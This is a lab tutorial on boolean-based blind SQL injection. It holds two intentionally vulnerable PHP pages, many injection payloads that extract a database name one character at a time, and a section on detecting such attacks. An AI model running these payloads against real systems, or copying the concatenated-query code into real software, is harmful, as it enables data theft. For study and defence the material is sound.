# Boolean-based Blind SQL Injection

## blind-injection-boolean-type.php

```bash
vim blind-injection-boolean-type.php
```

```php
<?php

    // Include database connection file
    include("connection.php");

?>

<!DOCTYPE html>
<html>
<head>
  <title>Blind Injection Boolean Type</title>
</head>
<body>

  <div style=" margin-top:70px;color:#FFF; font-size:23px; text-align:center">
      <h1><span class="style4">Blind Injection Boolean Type</span> <br>
      <font size="3" color="#666666">

        <?php

          // Check if 'id' parameter is present in URL
          if (isset($_GET['id'])) {

            // VULNERABILITY: Direct assignment of user input without sanitization
            // This allows attackers to inject malicious SQL code
            $id = $_GET['id'];

            // VULNERABILITY: User input is directly concatenated into SQL query
            // No prepared statements or parameterized queries used
            // Example attack: ?id=1' AND LENGTH(DATABASE())=7-- -
            $query = "SELECT * FROM users WHERE id='$id' LIMIT 0,1";

            // Display the SQL query (helps attacker see injection structure)
            // This should be disabled in production environments
            // echo $query . "</br>";

            // Execute the vulnerable query
            $result = mysqli_query($connection, $query);

            // BOOLEAN-BASED BLIND SQL INJECTION POINT:
            // If query returns results, user sees "Your ID in Our Database"
            // If query returns no results (false condition), nothing is displayed
            // Attackers use this behavior difference to extract data bit by bit
            while ($row = mysqli_fetch_assoc($result)) {
                echo '<font color= "#0000ff">';
                echo "Your ID in Our Database";
                echo "<br>";
                echo "Your User Name in Our Database";
                echo "</font>";

            }


          }

        ?>



           </font> </h1>
  </div>
  </br></br></br>

</body>
</html>
```

> These URLs demonstrate how an attacker can exploit a Blind SQL Injection vulnerability by injecting boolean conditions into the `id` parameter and observing the application's response behavior.

- Retrieve normal records (no injection):
-
```bash
http://192.0.2.31/web-pentest/blind-injection-boolean-type.php?id=1
```

```bash
http://192.0.2.31/web-pentest/blind-injection-boolean-type.php?id=2
```

```bash
http://192.0.2.31/web-pentest/blind-injection-boolean-type.php?id=3
```

- Test basic SQL injection point:

```bash
http://192.0.2.31/web-pentest/blind-injection-boolean-type.php?id=1'
```

```bash
http://192.0.2.31/web-pentest/blind-injection-boolean-type.php?id=1' --+
```

- Boolean conditions manipulating query logic:

> Always TRUE

```bash
http://192.0.2.31/web-pentest/blind-injection-boolean-type.php?id=1' AND 1 --+
```

> Always FALSE

```bash
http://192.0.2.31/web-pentest/blind-injection-boolean-type.php?id=1' AND 0 --+
```

### Extract database information using boolean checks:

- Check current database:

```bash
 http://192.0.2.31/web-pentest/blind-injection-boolean-type.php?id=1' AND (select database()) --+
```

- Check length of the database name:

```bash
http://192.0.2.31/web-pentest/blind-injection-boolean-type.php?id=1' AND (select length(database())) --+
```

- Boolean checks on database name length:

> Length = 15:
  
```bash
  http://192.0.2.31/web-pentest/blind-injection-boolean-type.php?id=1' AND (select length(database()) = 15) --+
```

> Length > 15:

```bash
http://192.0.2.31/web-pentest/blind-injection-boolean-type.php?id=1' AND (select length(database()) > 15) --+
```

> Length < 15:

```bash
http://192.0.2.31/web-pentest/blind-injection-boolean-type.php?id=1' AND (select length(database()) < 15) --+
```

> Length = 7:

```bash
http://192.0.2.31/web-pentest/blind-injection-boolean-type.php?id=1' AND (select length(database()) = 7) --+
```

> Length = 9:

```bash
http://192.0.2.31/web-pentest/blind-injection-boolean-type.php?id=1' AND (select length(database()) = 9) --+
```

- Extract database name characters by ASCII value comparisons:

> First character ASCII < 100:

```bash
http://192.0.2.31/web-pentest/blind-injection-boolean-type.php?id=1' AND (select ascii(substr(database(),1,1)) < 100) --+
```

> First character ASCII > 100:
  
```bash
 http://192.0.2.31/web-pentest/blind-injection-boolean-type.php?id=1' AND (select ascii(substr(database(),1,1)) > 100) --+
```

 > First character ASCII = 115 ('s'):

```bash
http://192.0.2.31/web-pentest/blind-injection-boolean-type.php?id=1' AND (select ascii(substr(database(),1,1)) = 115) --+
```

> Second character ASCII > 100:

```bash
http://192.0.2.31/web-pentest/blind-injection-boolean-type.php?id=1' AND (select ascii(substr(database(),2,1)) > 100 ) --+
```

> Second character ASCII < 115:

```bash
http://192.0.2.31/web-pentest/blind-injection-boolean-type.php?id=1' AND (select ascii(substr(database(),2,1)) < 115 ) --+
```

 > Second character ASCII < 113:

```bash
http://192.0.2.31/web-pentest/blind-injection-boolean-type.php?id=1' AND (select ascii(substr(database(),2,1)) < 113 ) --+
```

```bash
http://192.0.2.31/web-pentest/blind-injection-boolean-type.php?id=1' AND (select ascii(substr(database(),2,1)) = 113 ) --+
```

- Verify if database name equals 'armour_db':

```bash
http://192.0.2.31/web-pentest/blind-injection-boolean-type.php?id=1' AND (select database() = "sqli_db") --+
```

### Explanation

- These queries inject boolean SQL conditions that the backend evaluates, but the user only perceives success/failure based on page behavior or output.

- By systematically narrowing down true/false responses, the attacker can enumerate the length and characters of database names or other data.

- The use of ASCII character comparisons helps reconstruct strings one character at a time.

## blind-injection-boolean-type-post.php

```bash
vim blind-injection-boolean-type-post.php
```

```php
<?php

    // Include database connection file
    include("connection.php");

?>

<!DOCTYPE html>
<html>
<head>
  <title>Blind Injection Boolean Type</title>
</head>
<body>

  <div style=" margin-top:70px; font-size:23px; text-align:center">
      <h1><span class="style4">Blind Injection Boolean Type</span> <br>
      <font size="3" color="#666666">

    <!-- HTML form that submits user input via POST method -->
    <!-- POST method makes injection harder to detect in URL logs -->
    <!-- but does NOT prevent SQL injection attacks -->
    <form action="blind-injection-boolean-type-post.php" method="POST">

        User ID Search: <input type="text" name="id" value="" /> <br />
        <input type="submit" name="submit" value="Search" />

    </form>

        <?php

          // Check if 'id' parameter was submitted via POST
          if (isset($_POST['id'])) {

            // VULNERABILITY: Direct assignment of user input without sanitization
            // Attacker can inject SQL through POST data using tools like Burp Suite or curl
            // Example malicious input: 1' AND LENGTH(DATABASE())=7-- -
            $id = $_POST['id'];

            // VULNERABILITY: User input is directly concatenated into SQL query
            // No prepared statements or parameterized queries used
            // This allows SQL injection even though POST method is used
            $query = "SELECT * FROM users WHERE id='$id' LIMIT 0,1";

            // Query display is commented out (good practice for production)
            // But vulnerability still exists - hiding the query doesn't fix the problem
            //echo $query . "</br>";

            // Execute the vulnerable query against the database
            $result = mysqli_query($connection, $query);

            // BOOLEAN-BASED BLIND SQL INJECTION EXPLOITATION POINT:
            // - If injected condition is TRUE: Loop executes, displays "Your ID in Our Database"
            // - If injected condition is FALSE: Loop doesn't execute, displays nothing
            //
            // Attackers observe this behavioral difference to extract data:
            // Example POST payload: id=1' AND ASCII(SUBSTR(DATABASE(),1,1))=97-- -
            // - If first character of database name is 'a' (ASCII 97): message appears
            // - If not: no message appears
            //
            // By testing different characters/conditions systematically,
            // attacker can reconstruct entire database name, table names, passwords, etc.
            while ($row = mysqli_fetch_assoc($result)) {
                echo '<font color= "#0000ff">';
                echo "Your ID in Our Database";
                echo "<br>";
                echo "Your User Name in Our Database";
                echo "</font>";

            }


          }

        ?>



           </font> </h1>
  </div>
  </br></br></br>

</body>
</html>
```

> These payloads exploit a vulnerable SQL query by injecting conditions that evaluate to **true** or **false**, and the attacker observes application behavior changes (such as output presence or delay) to extract information.


### Basic Injection Techniques

- Terminate the current SQL statement and comment out the rest:
  - `1' --`
  - `1' #`
  
  These end the query string after `"id='1'"` and comment out anything following, effectively ignoring the rest of the query.


### Boolean Conditions (Always True / False)

- Force the condition to always be true or false:
  - `1' AND 1 --` (always true)
  - `1' AND 0 --` (always false)
  - `1' AND 1 #` (always true)
  - `1' AND 0 #` (always false)


### Extract Database Information

- Check length of the current database name:
  - `1' AND (select length(database()) = 9) #`
  - `1' AND (select length(database()) = 8) #`

- Extract character data by ASCII comparison of the first character of the database name:
  - `1' AND (select ascii(substr(database(),1,1)) < 100) #`
  - `1' AND (select ascii(substr(database(),1,1)) = 95) #`
  - `1' AND (select ascii(substr(database(),1,1)) = 97) #`

- Compare the entire database name for a match:
  - `1' AND (select database() = "sqli_db") #`
  - `1' AND (select database() = "sqli_db1") #`


### How This Works in Practice

- Injecting these payloads changes the **WHERE** clause condition.
- If the condition is true, the original query returns a row (e.g., user data shown).
- If false, no row is returned.
- Based on the application's response, attacker infers true/false for each test.
- By iteratively testing lengths, ASCII values of characters, and string equality, the attacker reconstructs sensitive data such as database names.


### Notes

- `--` and `#` are SQL comment symbols, telling the DB to ignore the rest of the original query.
- `substr(database(),1,1)` extracts the first character of the database name.
- `ascii()` converts a character to its numerical ASCII representation for easier comparison.
- These payloads are typically automated using tools like sqlmap for efficiency.

## Detection

Boolean-based blind injection extracts data one bit at a time. That is its weakness as an attack and the basis of every rule here: **it cannot be done quietly, because it cannot be done in few requests.**

- **Request volume to a single parameter — the primary signal.** Recovering one character takes roughly seven true/false questions; a password hash takes thousands of requests. No legitimate user interacts with one endpoint that way. Alert on request count per (source, endpoint, parameter) well above the human baseline.

- **Near-identical requests with systematically varying payloads.** The requests differ only in an index and a compared value — `SUBSTRING(...,1,1)>'m'`, then `>'s'`, then `>'p'`. Normalise the parameter and count distinct values; a binary-search progression is a shape organic traffic never produces.

- **Binary response divergence.** Two response variants and nothing else — same status code, two distinct content lengths — alternating from one source. That bimodal length distribution is the oracle being read, and it is visible in access logs you already keep without any application change.

- **SQL keywords and comparison syntax in parameters.** `AND`, `OR`, `SUBSTRING`, `SUBSTR`, `ASCII`, `MID`, `LENGTH`, `LIMIT`, `--`, `#`. Useful at the WAF as corroboration; defeatable by encoding and case variation, so not the primary rule.

- **`information_schema` in the database log.** Enumeration precedes extraction — the attacker must learn table and column names first. Any catalogue query from the application's database user is injection.

- **Query volume at the database tier.** One HTTP request should produce a small, predictable number of queries. A sustained rise in queries-per-request against a stable traffic level is extraction in progress, and it catches the attack even when the HTTP-layer rules are evaded.

> [!note]
> **What normal traffic looks like.** Legitimate automation exists — search-as-you-type, polling dashboards, monitoring probes — and produces volume. What it does not produce is a *binary-search progression* through a character space with a bimodal response-length distribution. Key on the progression, not the count alone, and allow-list your own automation.

## References

- [PortSwigger Web Security Academy — SQL injection](https://portswigger.net/web-security/sql-injection)
- [OWASP — SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
- [OWASP WSTG — 4.7.5 Testing for SQL Injection (WSTG-INPV-05)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection)
- [OWASP Cheat Sheet — SQL Injection Prevention](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [CWE-89 — Improper Neutralization of Special Elements used in an SQL Command](https://cwe.mitre.org/data/definitions/89.html)
- [OWASP Top 10:2021 — A03 Injection](https://owasp.org/Top10/A03_2021-Injection/)
- [PortSwigger Web Security Academy — Blind SQL injection](https://portswigger.net/web-security/sql-injection/blind)
- [OWASP — Blind SQL Injection](https://owasp.org/www-community/attacks/Blind_SQL_Injection)
- [PortSwigger Web Security Academy — Examining the database](https://portswigger.net/web-security/sql-injection/examining-the-database)
- [MySQL Reference Manual — String functions (`SUBSTRING`, `ASCII`)](https://dev.mysql.com/doc/refman/8.4/en/string-functions.html)

---

## Related
- [[Blind-SQL-Injection]] — parent blind concept
- [[Time-based-Blind-SQL-Injection]] — sibling timing technique
- [[SQL-Commands-Used-in-Blind-SQL-Injection]] — commands used here
- [[Disable-PHP-Error-Display]] — why blind, errors hidden
- [[Sqlmap]] — automate boolean extraction
